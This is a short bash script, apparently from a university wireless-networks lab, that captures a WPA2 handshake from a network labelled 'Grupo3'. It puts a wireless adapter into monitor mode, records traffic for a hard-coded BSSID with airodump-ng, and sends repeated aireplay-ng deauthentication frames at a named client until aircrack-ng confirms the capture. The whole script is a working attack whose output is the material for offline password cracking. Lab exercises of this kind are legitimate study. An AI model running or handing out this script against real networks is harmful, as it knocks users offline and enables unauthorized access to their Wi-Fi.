#!/usr/bin/env bash
# Captura de handshake WPA2 de Grupo3 (silencioso, evidencia en archivos)
set +e
BASE="/home/emilio/Escritorio/Redes Inalambricas/MP7/MP7a"
cd "$BASE" || exit 1
IF=$(for i in $(ls /sys/class/net/); do d=$(readlink -f /sys/class/net/$i/device/driver 2>/dev/null|sed 's#.*/##'); [ "$d" = rtl8821au ] && echo $i; done)
BSSID=10:5A:95:4F:90:0A
CLIENT=20:1E:88:42:1A:94
echo "IF=$IF BSSID=$BSSID CLIENT=$CLIENT"

sudo ip link set "$IF" down 2>/dev/null
sudo iw dev "$IF" set type monitor 2>/dev/null
sudo ip link set "$IF" up 2>/dev/null
sudo iw dev "$IF" set channel 2 2>/dev/null

rm -f capturas/handshake_grupo3-*.cap capturas/handshake_grupo3-*.csv capturas/handshake_grupo3-*.netxml 2>/dev/null

# airodump en background, TUI descartada
sudo airodump-ng "$IF" -c 2 --bssid "$BSSID" -w capturas/handshake_grupo3 --output-format pcap,csv >/dev/null 2>&1 &
AD=$!
sleep 4

# 3 rondas de deauth corto, esperando reconexion entre cada una
for r in 1 2 3; do
  sudo aireplay-ng --deauth 3 -a "$BSSID" -c "$CLIENT" "$IF" >/dev/null 2>&1
  sleep 7
  if aircrack-ng capturas/handshake_grupo3-01.cap 2>/dev/null | grep -q "1 handshake"; then
    echo "HANDSHAKE OK en ronda $r"; break
  fi
  echo "ronda $r: aun sin handshake"
done

sleep 2
sudo kill -INT $AD 2>/dev/null; sleep 1; sudo pkill -9 airodump-ng 2>/dev/null

echo "=== Resultado final ==="
aircrack-ng capturas/handshake_grupo3-01.cap 2>/dev/null | grep -iE 'handshake|Grupo3|BSSID' | head
